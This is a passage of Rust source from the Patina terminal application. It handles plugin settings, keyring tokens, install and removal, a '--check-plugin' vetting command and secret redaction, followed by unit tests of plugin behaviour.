                tr("Plugin “{plugin}”: settings not saved, a value is not valid."),
                &[("plugin", &title)],
            ));
            return;
        };
        let mut file = plugin.fields.file;
        if let Some(home) = config_home {
            let path = fields::values_path(&home, name);
            if let Err(error) = fields::save(&path, name, &values) {
                let title = plugin.title().to_owned();
                self.add_notice(fill(
                    tr("Plugin “{plugin}”: {error}"),
                    &[("plugin", &title), ("error", &error.to_string())],
                ));
                return;
            }
            file = true;
        }
        plugin.fields = Fields::new(manifest, values, Vec::new(), file);
        // A load running now read the values before this save.
        self.plugins.grants_changed = true;
        self.show_toast(tr("Settings saved.").to_owned());
    }

    /// The row of a token of plugin `name` for the page (`setting`: a secret settings field).
    fn plugin_secret_row(
        &self,
        name: &str,
        setting: Option<&str>,
        spec: &plugin::manifest::SecretSpec,
    ) -> settings_plugins::SecretRow {
        settings_plugins::SecretRow {
            label: spec.label_in(crate::i18n::language()).to_owned(),
            hosts: spec.hosts.iter().map(HostEntry::id).collect(),
            status: self
                .plugins
                .token_states
                .get(&secret::slot(name, setting))
                .cloned()
                .unwrap_or(TokenStatus::Checking),
        }
    }

    /// Runs `job` on the keyring in the background, for keyring slot `slot` of plugin `name`
    /// and its keyring attribute `key`; the outcome comes back as `Msg::TokenDone` (`saved`: a
    /// token was saved).
    fn plugin_keyring_task(
        &self,
        name: &str,
        slot: String,
        key: String,
        saved: bool,
        job: impl FnOnce(&dyn SecretStore, &str, &str) -> Result<(), SecretError> + Send + 'static,
    ) -> Task<Message> {
        let store = self.plugins.store();
        let plugin = name.to_owned();
        Task::perform(
            updater::blocking(move || job(&*store, &slot, &key).map_err(|error| error.message())),
            move |result| {
                Message::Plugin(Msg::TokenDone {
                    plugin: plugin.clone(),
                    saved,
                    result: Arc::new(result.and_then(std::convert::identity)),
                })
            },
        )
    }

    /// The action log, newest first.
    #[cfg(test)]
    pub(crate) fn plugin_log(&self) -> Vec<Entry> {
        self.plugin_log_newest(usize::MAX)
    }

    /// The newest `max` entries of the action log, newest first.
    fn plugin_log_newest(&self, max: usize) -> Vec<Entry> {
        self.plugins.log.as_ref().map_or_else(Vec::new, |log| {
            log.lock()
                .unwrap_or_else(|poisoned| poisoned.into_inner())
                .entries()
                .rev()
                .take(max)
                .cloned()
                .collect()
        })
    }

    /// Empties the action log.
    pub(crate) fn plugin_log_clear(&mut self) {
        if let Some(log) = &self.plugins.log {
            log.lock()
                .unwrap_or_else(|poisoned| poisoned.into_inner())
                .clear();
        }
    }
}

/// `patina --check-plugin <file>`: checks a plugin file the way an install would (format,
/// manifest, signature, module) and calls it once per call it offers, without installing it or
/// touching the installed plugins. Requests a plugin asks for are checked against its servers
/// but never sent: the plugin gets one `fetched` call in which every request failed. Prints a
/// report; the exit code is 0 when all is well.
pub(crate) fn check_plugin(file: &Path) -> i32 {
    let bytes = match crate::config::read_capped_to(file, plugin::archive::MAX_ARCHIVE) {
        Ok(bytes) => bytes,
        Err(error) => {
            eprintln!("patina: {}: {error}", file.display());
            return 2;
        }
    };
    let runtime = match Runtime::start() {
        Ok(runtime) => runtime,
        Err(error) => {
            eprintln!("patina: the plugin runtime could not start: {error}");
            return 2;
        }
    };
    let (ok, lines) = check_report(&bytes, &runtime);
    for line in lines {
        println!("{line}");
    }
    i32::from(!ok)
}

/// The spec of a token of `manifest`: the `[secret]` one or that of a secret settings field.
fn spec_of<'a>(
    manifest: &'a plugin::manifest::Manifest,
    which: &SecretRef,
) -> Option<&'a plugin::manifest::SecretSpec> {
    manifest
        .tokens()
        .into_iter()
        .find(|(token, _)| token == which)
        .map(|(_, spec)| spec)
}

/// The spec of the token of `plugin` that `setting` names (`None`: the `[secret]` one).
fn token_spec<'a>(
    plugin: &'a Plugin,
    setting: Option<&str>,
) -> Option<&'a plugin::manifest::SecretSpec> {
    let which = match setting {
        Some(key) => SecretRef::Setting(key.to_owned()),
        None => SecretRef::Main,
    };
    spec_of(&plugin.installed.manifest, &which)
}

/// Whether the token `which` saved for `installed` (the `[secret]` one or that of a secret
/// settings field, the same rule for each) stays with the reviewed version: only when both ask
/// for it, the new one is signed with the installed version's key (an unsigned file or a changed
/// key may come from anyone) and it sends the token the same way (header and prefix) to the same
/// servers. A changed token is a new token.
///
/// With nothing installed (the plugin was removed and its tokens kept), a token of the new
/// version stays when the file is signed with the remembered key: keyring items are bound to that
/// key, so only that publisher's plugins read them, and the review shows the servers each token
/// goes to.
pub(crate) fn token_kept(
    review: &Review,
    installed: Option<&Installed>,
    which: &SecretRef,
) -> bool {
    let Some(installed) = installed else {
        return matches!(review.trust, plugin::trust::Trust::Known { .. })
            && spec_of(&review.manifest, which).is_some();
    };
    let (Some(new), Some(old)) = (
        spec_of(&review.manifest, which),
        spec_of(&installed.manifest, which),
    ) else {
        return false;
    };
    let servers = |spec: &plugin::manifest::SecretSpec| -> BTreeSet<HostEntry> {
        spec.hosts.iter().cloned().collect()
    };
    !review.trust.is_danger()
        && review.trust.key().is_some()
        && review.trust.key() == installed.key.as_deref()
        && new.header.eq_ignore_ascii_case(&old.header)
        && new.prefix == old.prefix
        && servers(new) == servers(old)
}

/// The keyring slots of the plugin of `review` whose tokens do not stay with the install: the
/// `[secret]` slot (an older version may have saved one) and every slot of the installed and the
/// new version, except those whose token stays ([`token_kept`]).
pub(crate) fn tokens_to_forget(review: &Review, installed: Option<&Installed>) -> Vec<String> {
    let name = &review.manifest.name;
    let mut which = vec![SecretRef::Main];
    let mut add = |manifest: &plugin::manifest::Manifest| {
        for (token, _) in manifest.tokens() {
            if !which.contains(&token) {
                which.push(token);
            }
        }
    };
    add(&review.manifest);
    if let Some(installed) = installed {
        add(&installed.manifest);
    }
    which
        .iter()
        .filter(|token| !token_kept(review, installed, token))
        .map(|token| secret::slot(name, token.setting()))
        .collect()
}

/// The values of the settings fields as they are saved: each must be valid for its field and
/// all of them together small enough; only the fields of `manifest` (not secrets) count, a
/// missing one gets its default.
fn checked_values(manifest: &plugin::manifest::Manifest, values: Values) -> Option<Values> {
    let mut checked = Values::default();
    for def in manifest.settings.iter().filter(|def| !def.is_secret()) {
        let value = match values.0.get(&def.key) {
            Some(value) => value.clone(),
            None => def.default_value()?,
        };
        fields::validate(def, &value).ok()?;
        checked.0.insert(def.key.clone(), value);
    }
    fields::check_total(&checked).ok()?;
    Some(checked)
}

/// The background half of `plugin_install`. With `forget`, those keyring slots are emptied (a
/// keyring that is not there holds no token); if that fails, nothing is installed. With
/// `values`, that values file of the settings fields is removed. Both happen once the new
/// version is ready to go in place, right before it does: an install that fails before that
/// (a full disk, a key store that cannot be rewritten) leaves the installed version its tokens
/// and settings, and the new version never starts with them.
fn install_plugin(
    review: &Review,
    granted: &BTreeSet<Right>,
    hosts: &BTreeSet<String>,
    reads: &BTreeSet<String>,
    dir: &Path,
    forget: Option<(&dyn SecretStore, &[String])>,
    values: Option<&Path>,
) -> Result<String, String> {
    let name = &review.manifest.name;
    let before_swap = || {
        let deleted = forget.map(|(store, slots)| {
            slots
                .iter()
                .map(|slot| store.delete(slot))
                .find(|result| !matches!(result, Ok(()) | Err(SecretError::Unavailable)))
                .unwrap_or(Ok(()))
        });
        match deleted {
            None | Some(Ok(()) | Err(SecretError::Unavailable)) => {}
            Some(Err(error)) => {
                log::warn!(
                    "plugins: {name} not installed: its old token could not be removed: {}",
                    error.message()
                );
                return Err(fill(
                    tr("Not installed: the token saved for this plugin could not be removed from the system keyring: {error}"),
                    &[("error", &error.message())],
                ));
            }
        }
        if let Some(path) = values {
            if let Err(error) = fields::delete(path) {
                log::warn!(
                    "plugins: {name} not installed: its old settings file {} could not be removed: {error}",
                    path.display()
                );
                return Err(fill(
                    tr("Plugin “{plugin}”: {error}"),
                    &[("plugin", name), ("error", &error.to_string())],
                ));
            }
        }
        // Nor what the plugin stored (as with the settings values: another publisher's file).
        if matches!(
            review.trust,
            plugin::trust::Trust::Changed { .. }
                | plugin::trust::Trust::Unsigned { was_signed: true }
        ) {
            if let Err(error) = plugin::store::remove(dir, name) {
                log::warn!(
                    "plugins: {name} not installed: its stored data could not be removed: {error}"
                );
                return Err(fill(
                    tr("Plugin “{plugin}”: {error}"),
                    &[("plugin", name), ("error", &error.to_string())],
                ));
            }
        }
        Ok(())
    };
    install::commit_with(
        review,
        granted,
        hosts,
        reads,
        dir,
        crate::clock::now_secs(),
        before_swap,
    )
    .map(|installed| installed.name().to_owned())
}

/// Removes the files of plugin `name`, then the tokens in keyring slots `slots` and the values
/// file `values` (background thread): the plugin's name or why it stays, and why a token stays if
/// one does. A keyring problem does not keep the plugin (no keyring: there is no token).
fn remove_plugin(
    dir: &Path,
    name: String,
    store: &dyn SecretStore,
    slots: &[String],
    values: Option<&Path>,
) -> (Result<String, String>, Option<String>) {
    if let Err(error) = install::remove(dir, &name) {
        return (Err(error.to_string()), None);
    }
    if let Err(error) = plugin::store::remove(dir, &name) {
        log::warn!("plugins: the stored data of {name} could not be removed: {error}");
    }
    if let Some(path) = values {
        if let Err(error) = fields::delete(path) {
            log::warn!(
                "plugins: the settings file {} could not be removed: {error}",
                path.display()
            );
        }
    }
    let failed = slots
        .iter()
        .map(|slot| store.delete(slot))
        .find(|result| !matches!(result, Ok(()) | Err(SecretError::Unavailable)));
    let token = match failed.unwrap_or(Ok(())) {
        Ok(()) | Err(SecretError::Unavailable) => None,
        Err(error) => {
            log::warn!(
                "plugins: the token of {name} could not be removed: {}",
                error.message()
            );
            Some(fill(
                tr("Removed, but its token could not be removed from the system keyring: {error}"),
                &[("error", &error.message())],
            ))
        }
    };
    (Ok(name), token)
}

/// The request of `--check-plugin` for `call`: no channels, the defaults of the settings fields,
/// and for a plugin with `pane.git` a sample repository (so the check shows what it asks for).
fn check_request(
    call: &Call,
    manifest: &plugin::manifest::Manifest,
    settings: Option<&api::SettingsJson>,
) -> Vec<u8> {
    let git = manifest.requests(Right::PaneGit).then(|| api::PaneGit {
        branch: Some("main".to_owned()),
        upstream: Some("main".to_owned()),
        remote: Some(api::GitRemote {
            host: "github.com".to_owned(),
            path: "octocat/hello-world".to_owned(),
        }),
    });
    api::request_json_git(
        call,
        manifest.api,
        crate::i18n::language(),
        &plugin::channels::Channels::new(),
        settings,
        git.as_ref(),
    )
}

/// A settings field as `--check-plugin` lists it: key, type, default (or where a secret goes).
fn setting_line(def: &fields::SettingDef) -> String {
    use fields::Kind;
    let quoted = |text: &str| format!("\"{}\"", plugin::shown(text, 60));
    let what = match &def.kind {
        Kind::Text { default, .. } => format!("text, default {}", quoted(default)),
        Kind::Number { default, min, max } => {
            format!("number {min}..{max}, default {default}")
        }
        Kind::Switch { default } => format!("switch, default {default}"),
        Kind::Choice { default, options } => {
            let values: Vec<&str> = options.iter().map(|option| option.value.as_str()).collect();
            format!(
                "choice of {}, default {}",
                values.join("|"),
                quoted(default)
            )
        }
        Kind::List { default, .. } => {
            let items: Vec<String> = default.iter().map(|item| quoted(item)).collect();
            format!("list, default [{}]", items.join(", "))
        }
        Kind::Multi { default, options } => {
            let values: Vec<&str> = options.iter().map(|option| option.value.as_str()).collect();
            let items: Vec<String> = default.iter().map(|item| quoted(item)).collect();
            format!(
                "multi of {}, default [{}]",
                values.join("|"),
                items.join(", ")
            )
        }
        Kind::Secret(spec) => {
            let hosts: Vec<String> = spec.hosts.iter().map(HostEntry::id).collect();
            format!("secret in {} for {}", spec.header, hosts.join(", "))
        }
    };
    format!(
        "setting: {} “{}” ({what})",
        def.key,
        plugin::shown(&def.label, fields::MAX_LABEL)
    )
}

/// The report of `check_plugin`: whether the plugin passed, and the lines to print.
fn check_report(bytes: &[u8], runtime: &Runtime) -> (bool, Vec<String>) {
    let mut lines = Vec::new();
    // `parse` refuses a file over the size limit first.
    let archive = match plugin::archive::parse(bytes) {
        Ok(archive) => archive,
        Err(error) => {
            lines.push(format!("error: {}", error.message()));
            return (false, lines);
        }
    };
    let manifest = match plugin::manifest::parse(&archive.manifest) {
        Ok(manifest) => manifest,
        Err(error) => {
            lines.push(format!("error: manifest.toml: {}", error.message()));
            return (false, lines);
        }
    };
    lines.push(format!(
        "plugin: {} {} ({})",
        manifest.name,
        manifest.version,
        plugin::shown(&manifest.title, plugin::manifest::MAX_TITLE)
    ));
    let rights: Vec<&str> = manifest.rights.iter().map(|right| right.id()).collect();
    lines.push(format!(
        "rights: {}",
        if rights.is_empty() {
            "(none)".to_owned()
        } else {
            rights.join(", ")
        }
    ));
    if !manifest.network.is_empty() {
        let hosts: Vec<String> = manifest
            .network
            .iter()
            .map(plugin::net::HostEntry::id)
            .collect();
        let mut network = hosts.join(", ");
        if manifest.api >= 3 {
            let transfer = &manifest.transfer;
            network.push_str(&format!(
                " (answers up to {} MiB, timeout {} s, connect {} s, gzip)",
                transfer.max_body >> 20,
                transfer.total.as_secs(),
                transfer.connect.as_secs()
            ));
        }
        lines.push(format!("network: {network}"));
    }
    if let Some(spec) = &manifest.secret {
        let hosts: Vec<String> = spec.hosts.iter().map(HostEntry::id).collect();
        lines.push(format!(
            "token: “{}” in {} for {}",
            spec.label,
            spec.header,
            hosts.join(", ")
        ));
    }
    lines.extend(manifest.settings.iter().map(setting_line));
    if !manifest.channels.is_empty() {
        lines.push(format!("publishes: {}", manifest.published().join(", ")));
    }
    if !manifest.reads.is_empty() {
        lines.push(format!("reads: {}", manifest.reads.join(", ")));
    }
    let mut ok = true;
    for right in &manifest.rights {
        if !manifest.grantable(*right) {
            lines.push(format!(
                "warning: the right {} is refused by this version of Patina",
                right.id()
            ));
        }
    }
    if plugin::powerful(manifest.api, &manifest.rights) {
        let what = if manifest.requests(Right::PaneSend) {
            "sends text"
        } else if manifest.requests(Right::Network) {
            "may send what it read to its servers"
        } else {
            "may publish what it read in its channels (through its store)"
        };
        lines.push(format!(
            "note: reads the screen and {what} (a powerful plugin)"
        ));
    }
    match &archive.signature {
        Some(sig) => match plugin::trust::verify(sig, archive.manifest.as_bytes(), &archive.wasm) {
            Ok(key) => lines.push(format!("signature: valid, key {key}")),
            Err(error) => {
                lines.push(format!("error: signature: {error}"));
                ok = false;
            }
        },
        None => lines.push("warning: not signed".to_owned()),
    }
    // A check keeps what the plugin stores in memory only.
    let kv = (manifest.api >= 3)
        .then(|| plugin::store::Store::memory(&manifest.name, plugin::store::MAX_TOTAL));
    if let Err(error) = runtime.load_with(
        &manifest.name,
        archive.wasm.clone(),
        LOAD_TIMEOUT,
        manifest.api,
        kv,
    ) {
        lines.push(format!("error: module: {error}"));
        return (false, lines);
    }
    lines.push("module: loaded".to_owned());
    let mut calls: Vec<(String, Call)> = Vec::new();
    if manifest.requests(Right::Hosts) {
        calls.push(("hosts".to_owned(), Call::Hosts));
    }
    if manifest.requests(Right::Snippets) {
        calls.push(("snippets".to_owned(), Call::Snippets));
    }
    if manifest.requests(Right::Status) {
        calls.push(("status".to_owned(), Call::Status));
    }
    if manifest.requests(Right::RuleSuggest) {
        calls.push(("rules".to_owned(), Call::Rules));
    }
    if manifest.refresh_interval > 0 {
        calls.push(("refresh".to_owned(), Call::Refresh));
    }
    if manifest.api >= 3 {
        calls.push(("start".to_owned(), Call::Start));
    }
    let reads = manifest.requests(Right::ScreenRead);
    for command in &manifest.commands {
        calls.push((
            format!("command {}", command.id),
            Call::Command {
                id: command.id.clone(),
                context: reads.then(|| Context {
                    screen: String::new(),
                    selection: None,
                    live: false,
                    host: None,
                }),
            },
        ));
    }
    // The plugin gets the defaults of its settings fields, as after installing it.
    let settings = manifest
        .has_plain_settings()
        .then(|| fields::to_json(&fields::defaults(&manifest.settings)));
    let settings = settings.as_ref();
    for (label, call) in calls {
        let request = check_request(&call, &manifest, settings);
        let answer = match runtime.call(&manifest.name, request, CALL_TIMEOUT) {
            Ok(answer) => answer,
            Err(error) => {
                lines.push(format!("error: {label}: {}", error.message()));
                ok = false;
                continue;
            }
        };
        let answer = match check_fetch(
            &manifest, settings, &label, &call, answer, runtime, &mut lines,
        ) {
            Some(answer) => answer,
            None => {
                ok = false;
                continue;
            }
        };
        if manifest.api >= 2 && call.fetch_origin().is_some() {
            match api::parse_fetch(&answer, manifest.api) {
                Ok(None) => {}
                Ok(Some(_)) => {
                    lines.push(format!(
                        "{label}: asks for more requests after they failed (not sent)"
                    ));
                    continue;
                }
                Err(error) => {
                    lines.push(format!("error: {label}: fetched: {}", error.message()));
                    ok = false;
                    continue;
                }
            }
        }
        match api::parse_output_with(
            &call,
            &answer,
            &manifest.name,
            &manifest.title,
            manifest.api,
            manifest.rights.contains(&Right::ScreenRead),
        ) {
            Ok(Output::Hosts { hosts, dropped, .. }) => lines.push(format!(
                "{label}: {} host(s), {dropped} left out",
                hosts.len()
            )),
            Ok(Output::Snippets { snippets, dropped }) => lines.push(format!(
                "{label}: {} snippet(s), {dropped} left out",
                snippets.len()
            )),
            Ok(Output::Rules {
                suggestions,
                dropped,
            }) => lines.push(format!(
                "{label}: {} rule suggestion(s), {dropped} left out",
                suggestions.len()
            )),
            Ok(Output::Actions(actions)) => {
                lines.push(format!("{label}: {} action(s)", actions.len()))
            }
            Err(OutputError::Reported(text)) => {
                lines.push(format!("{label}: the plugin reported: {text}"))
            }
            Err(error) => {
                lines.push(format!("error: {label}: {}", error.message()));
                ok = false;
            }
        }
    }
    runtime.unload(&manifest.name);
    lines.push(
        if ok {
            "result: ok"
        } else {
            "result: problems found"
        }
        .to_owned(),
    );
    (ok, lines)
}

/// A fetch answer to `call` in `--check-plugin`: reports the requests (refused ones are
/// errors), sends none of them and calls the plugin once more with every request failed. The
/// answer to go on with, or `None` after an error (already reported).
fn check_fetch(
    manifest: &plugin::manifest::Manifest,
    settings: Option<&api::SettingsJson>,
    label: &str,
    call: &Call,
    answer: Vec<u8>,
    runtime: &Runtime,
    lines: &mut Vec<String>,
) -> Option<Vec<u8>> {
    let Some(origin) = call.fetch_origin().filter(|_| manifest.api >= 2) else {
        return Some(answer);
    };
    let fetch = match api::parse_fetch(&answer, manifest.api) {
        Ok(Some(fetch)) => fetch,
        Ok(None) => return Some(answer),
        Err(error) => {
            lines.push(format!("error: {label}: {}", error.message()));
            return None;
        }
    };
    let mut fine = true;
    let mut servers: Vec<String> = Vec::new();
    let rules: Vec<(SecretRef, TokenRule<'_>)> = manifest
        .tokens()
        .into_iter()
        .map(|(which, spec)| {
            let rule = TokenRule {
                header: &spec.header,
                hosts: &spec.hosts,
            };
            (which, rule)
        })
        .collect();
    for raw in &fetch.requests {
        match plugin::net::plan(&manifest.network, raw, &rules) {
            Ok(_) if manifest.api >= 3 && manifest.transfer.with_request(raw).is_none() => {
                lines.push(format!(
                    "error: {label}: the request {} is refused (timeout and connect_timeout are 1 to 300 seconds)",
                    raw.id
                ));
                fine = false;
            }
            Ok(plan) => servers.push(plan.host.id()),
            Err(_) => {
                lines.push(format!(
                    "error: {label}: the request {} is refused (HTTPS to a server of [network] only, GET or POST, allowed headers, the token only to its servers)",
                    raw.id
                ));
                fine = false;
            }
        }
    }
    lines.push(format!(
        "{label}: fetch {} request(s) to {} (not sent by --check-plugin)",
        fetch.requests.len(),
        if servers.is_empty() {
            "-".to_owned()
        } else {
            servers.join(", ")
        }
    ));
    if !fine {
        return None;
    }
    let fetched = Call::Fetched {
        origin,
        command: match call {
            Call::Command { id, .. } => Some(id.clone()),
            _ => None,
        },
        state: fetch.state,
        responses: fetch
            .requests
            .iter()
            .map(|raw| api::Response {
                id: raw.id.clone(),
                result: Err(plugin::net::FetchError::Failed),
            })
            .collect(),
    };
    let request = check_request(&fetched, manifest, settings);
    match runtime.call(&manifest.name, request, CALL_TIMEOUT) {
        Ok(answer) => Some(answer),
        Err(error) => {
            lines.push(format!("error: {label}: fetched: {}", error.message()));
            None
        }
    }
}

/// `call` with every value of the vault, and of the password managers read since, replaced by
/// its placeholder in the texts taken from a pane (a plugin may be allowed to read the screen,
/// a selection or a rule's text, never a secret that stands in them).
fn without_secrets(call: &Call) -> std::borrow::Cow<'_, Call> {
    use crate::secrets::mask::{active, redact_in_place};
    if !active() {
        return std::borrow::Cow::Borrowed(call);
    }
    let mut call = call.clone();
    let hide = |text: &mut String| {
        redact_in_place(text);
    };
    match &mut call {
        Call::Command {
            context: Some(context),
            ..
        } => {
            hide(&mut context.screen);
            context.selection.iter_mut().for_each(hide);
        }
        Call::Menu { selection, .. } => selection.iter_mut().for_each(hide),
        Call::RuleEvent(event) => {
            event.command.iter_mut().for_each(hide);
            event.values.values_mut().for_each(hide);
        }
        Call::Enrich { iocs } => iocs.iter_mut().for_each(|(_, value)| hide(value)),
        _ => {}
    }
    std::borrow::Cow::Owned(call)
}

#[cfg(test)]
mod tests {
    use std::sync::{Arc, Mutex};
    use std::time::{Duration, Instant};

    use iced::widget::pane_grid::Axis;

    use super::{check_report, env_safe_mode, first_line, Kind, Msg, Off, Plugins, State};
    use crate::plugin::actlog::Outcome;
    use crate::plugin::api::Call;
    use crate::plugin::exchange;
    use crate::plugin::net::{FetchError, Fetched, Fetcher, Plan, SecretRef};
    use crate::plugin::{fixtures, CallError, Caller, Right};
    use crate::plugin_rt::Runtime;
    use crate::session::PaneId;
    use crate::{guard, palette_entries, App, Message};

    #[test]
    fn texts_from_a_pane_reach_a_plugin_without_the_values_of_the_vault_and_the_managers() {
        use crate::plugin::api::{Context, RuleEvent};
        use crate::secrets::{mask, SecretValue};
        use std::borrow::Cow;
        mask::tests::publish_values(&["Vault-Pass-77"]);
        mask::learn(&[SecretValue::new(b"Keyring-Pass-88")]);
        let command = Call::Command {
            id: "x".into(),
            context: Some(Context {
                screen: "ok Vault-Pass-77\nKeyring-Pass-88 end".into(),
                selection: Some("Keyring-Pass-88".into()),
                live: true,
                host: None,
            }),
        };
        let Cow::Owned(Call::Command {
            context: Some(context),
            ..
        }) = super::without_secrets(&command)
        else {
            panic!("a changed copy");
        };
        assert_eq!(context.screen, "ok [SECRET]\n[SECRET] end");
        assert_eq!(context.selection.as_deref(), Some("[SECRET]"));
        let menu = Call::Menu {
            id: "m".into(),
            on: crate::plugin::extend::On::Selection,
            live: true,
            selection: Some("a Vault-Pass-77 b".into()),
            host: None,
        };
        let Cow::Owned(Call::Menu { selection, .. }) = super::without_secrets(&menu) else {
            panic!("a changed copy");
        };
        assert_eq!(selection.as_deref(), Some("a [SECRET] b"));
        let rule = Call::RuleEvent(Box::new(RuleEvent {
            rule: "r".into(),
            trigger: "output",
            event: None,
            host: None,
            live: true,
            exit: None,
            command: Some("login Keyring-Pass-88".into()),
            values: [("pw".to_owned(), "Vault-Pass-77".to_owned())].into(),
            channel: None,
            data: None,
        }));
        let Cow::Owned(Call::RuleEvent(event)) = super::without_secrets(&rule) else {
            panic!("a changed copy");
        };
        assert_eq!(event.command.as_deref(), Some("login [SECRET]"));
        assert_eq!(event.values["pw"], "[SECRET]");
        // Nothing to look for (the vault is locked): the call goes as it is, without a copy.
        mask::publish(None);
        assert!(matches!(super::without_secrets(&command), Cow::Borrowed(_)));
    }

    /// Every request fails: the HTTPS client of the tests unless one brings its own fake.
    pub(super) struct Offline;

    impl Fetcher for Offline {
        fn fetch(
            &self,
            _: &Plan,
            _: Option<(&str, &str)>,
            _: Duration,
        ) -> Result<Fetched, FetchError> {
            Err(FetchError::Failed)
        }
    }

    /// Answers every request with a small JSON body and keeps the URLs it was asked for.
    #[derive(Default)]
    struct Canned {
        urls: Mutex<Vec<String>>,
    }

    impl Fetcher for Canned {
        fn fetch(
            &self,
            plan: &Plan,
            auth: Option<(&str, &str)>,
            _: Duration,
        ) -> Result<Fetched, FetchError> {
            assert!(auth.is_none(), "no token without [secret]");
            self.urls.lock().unwrap().push(plan.url());
            Ok(Fetched {
                status: 200,
                content_type: b"application/json".to_vec(),
                location: Vec::new(),
                body: br#"{"alarms":2}"#.to_vec(),
            })
        }
    }

    /// Answers the calls with these texts in turn (the last one again when they run out) and
    /// keeps the requests.
    struct Script {
        answers: Vec<&'static str>,
        requests: Mutex<Vec<String>>,
    }

    impl Script {
        fn new(answers: &[&'static str]) -> Self {
            Self {
                answers: answers.to_vec(),
                requests: Mutex::new(Vec::new()),
            }
        }
    }

    impl Caller for Script {
        fn call(&self, _: &str, input: Vec<u8>, _: Duration) -> Result<Vec<u8>, CallError> {
            let mut requests = self.requests.lock().unwrap();
            requests.push(String::from_utf8(input).unwrap());
            let at = (requests.len() - 1).min(self.answers.len() - 1);
            Ok(self.answers[at].as_bytes().to_vec())
        }
    }

    /// A plugin of API 2 with two servers and a refresh call.
    const NET: &str = "api = 2\nname = \"net\"\nversion = \"1.0.0\"\nauthor = \"Test\"\ndescription = \"Alarms.\"\nrights = [\"network\", \"status\", \"palette\"]\nrefresh_interval = 60\n\n[[command]]\nid = \"go\"\ntitle = \"Go\"\n\n[network]\nhosts = [\"alarms.example.com\", \"other.example\"]\n";
    const FETCH: &str =
        r#"{"fetch":[{"id":"a","url":"https://alarms.example.com/v1/alarms"}],"state":"s1"}"#;
    const SHOW: &str = r#"{"actions":[{"status":{"text":"2 alarms","secs":30}}]}"#;

    /// An app with the plugin `net`, every server approved, the network requests going to
    /// `fetcher`.
    fn net_app(fetcher: Arc<dyn Fetcher>) -> App {
        let mut app = crate::test_env::app();
        app.plugins = Plugins::with_fetcher(
            vec![fixtures::installed_from(NET)],
            Arc::new(Fake::default()),
            fetcher,
        );
        app
    }

    fn hosts_of(app: &App, call: &Call) -> Vec<String> {
        let job = app.plugin_job("net", call).expect("a job");
        job.hosts.iter().map(|host| host.id()).collect()
    }

    /// Answers every call with a fixed text and counts the calls.
    #[derive(Default)]
    struct Fake {
        calls: Mutex<Vec<String>>,
    }

    impl Caller for Fake {
        fn call(&self, plugin: &str, input: Vec<u8>, _: Duration) -> Result<Vec<u8>, CallError> {
            self.calls
                .lock()
                .unwrap()
                .push(format!("{plugin}:{}", String::from_utf8_lossy(&input)));
            Ok(br#"{"actions":[]}"#.to_vec())
        }
    }

    fn app_with(rights: &[&str]) -> App {
        let mut app = crate::test_env::app();
        app.plugins = Plugins::with(
            vec![fixtures::installed("demo", rights, &["go"])],
            Arc::new(Fake::default()),
        );
        app
    }

    fn reply(app: &mut App, kind: Kind, pane: Option<PaneId>, answer: &str) {
        let _ = app.update(Message::Plugin(Msg::Reply {
            plugin: "demo".to_owned(),
            load: app.plugins.generation,
            kind,
            pane,
            result: Ok(answer.as_bytes().to_vec()),
        }));
    }

    fn send(app: &mut App, pane: PaneId, to: &str, text: &str) {
        let answer = serde_json::json!({
            "actions": [{"send": {"to": to, "text": text}}]
        })
        .to_string();
        reply(app, Kind::Command, Some(pane), &answer);
    }

    #[test]
    fn without_plugins_no_runtime_starts() {
        let mut app = crate::test_env::app();
        assert!(!app.plugins.running());
        // Tests have no data folder: nothing is read, nothing starts.
        let _ = app.start_plugins(false);
        assert!(!app.plugins.running() && app.plugins.list.is_empty());
        let _ = app.start_plugins(true);
        assert_eq!(app.plugins.off, Some(Off::SafeMode));
        assert!(env_safe_mode(Some("1")) && !env_safe_mode(Some("0")) && !env_safe_mode(None));
    }

    #[test]
    fn text_for_one_pane_that_is_not_live_is_typed_at_once() {
        let mut app = app_with(&["palette", "pane.send"]);
        let id = app.focused().id;
        send(&mut app, id, "active", "echo hi");
        assert!(app.w.pending_run.is_none());
        assert_eq!(app.focused().line.line(), "echo hi");
        assert_eq!(fixtures::outcomes(&app, Right::PaneSend), [Outcome::Sent]);
        assert_eq!(fixtures::outcomes(&app, Right::Palette), [Outcome::Ok]);
    }

    #[test]
    fn a_live_pane_asks_first_and_logs_the_answer() {
        let mut app = app_with(&["palette", "pane.send"]);
        let id = app.focused().id;
        app.focused_mut().live = true;
        app.focused_mut().host = Some("db-live-1".to_owned());
        send(&mut app, id, "active", "systemctl restart db\nexit");
        let pending = app.w.pending_run.as_ref().expect("asks first");
        let plugin = pending.warning.plugin.as_ref().expect("names the plugin");
        assert_eq!(plugin.name, "demo");
        assert_eq!(pending.warning.hosts, ["db-live-1"]);
        assert_eq!(pending.warning.line, "systemctl restart db …");
        assert!(guard::question(pending).contains("db-live-1"));
        assert_eq!(app.focused().line.line(), "", "nothing typed yet");
        let _ = app.update(Message::Guard(guard::Msg::Cancel));
        assert_eq!(app.focused().line.line(), "");
        send(&mut app, id, "active", "uptime");
        let _ = app.update(Message::Guard(guard::Msg::Run));
        assert_eq!(app.focused().line.line(), "uptime");
        assert_eq!(
            fixtures::outcomes(&app, Right::PaneSend),
            [
                Outcome::Held,
                Outcome::Declined,
                Outcome::Held,
                Outcome::Sent
            ]
        );
    }

    #[test]
    fn a_held_text_counts_as_declined_when_the_dropdown_window_hides() {
        use crate::instance::{Command, Request};
        let mut app = app_with(&["palette", "pane.send"]);
        app.w.window = Some(iced::window::Id::unique());
        let toggle = |app: &mut App| {
            let _ = app.update(Message::Instance(Request::new(Command::ToggleDropdown)));
        };
        toggle(&mut app);
        assert!(app.w.dropdown);
        let id = app.focused().id;
        app.focused_mut().live = true;
        send(&mut app, id, "active", "uptime");
        assert!(app.w.pending_run.is_some(), "asks first");
        toggle(&mut app);
        let win = app.windows().find(|win| win.dropdown).unwrap();
        assert!(win.hidden() && win.pending_run.is_none());
        assert_eq!(
            fixtures::outcomes(&app, Right::PaneSend),
            [Outcome::Held, Outcome::Declined]
        );
        assert_eq!(app.any_pane(id).unwrap().line.line(), "", "nothing typed");
    }

    #[test]
    fn broadcast_asks_first_and_next_wraps() {
        let mut app = app_with(&["palette", "pane.send"]);
        let first = app.focused().id;
        app.split_focused(Axis::Vertical);
        let second = app.focused().id;
        assert_ne!(first, second);
        assert_eq!(
            app.plugin_target(second, crate::plugin::api::SendTo::Next),
            Some(first)
        );
        assert_eq!(
            app.plugin_target(first, crate::plugin::api::SendTo::Next),
            Some(second)
        );
        // "next" from the second pane types into the first one.
        send(&mut app, second, "next", "ls");
        assert_eq!(app.pane_by_id(first).unwrap().line.line(), "ls");
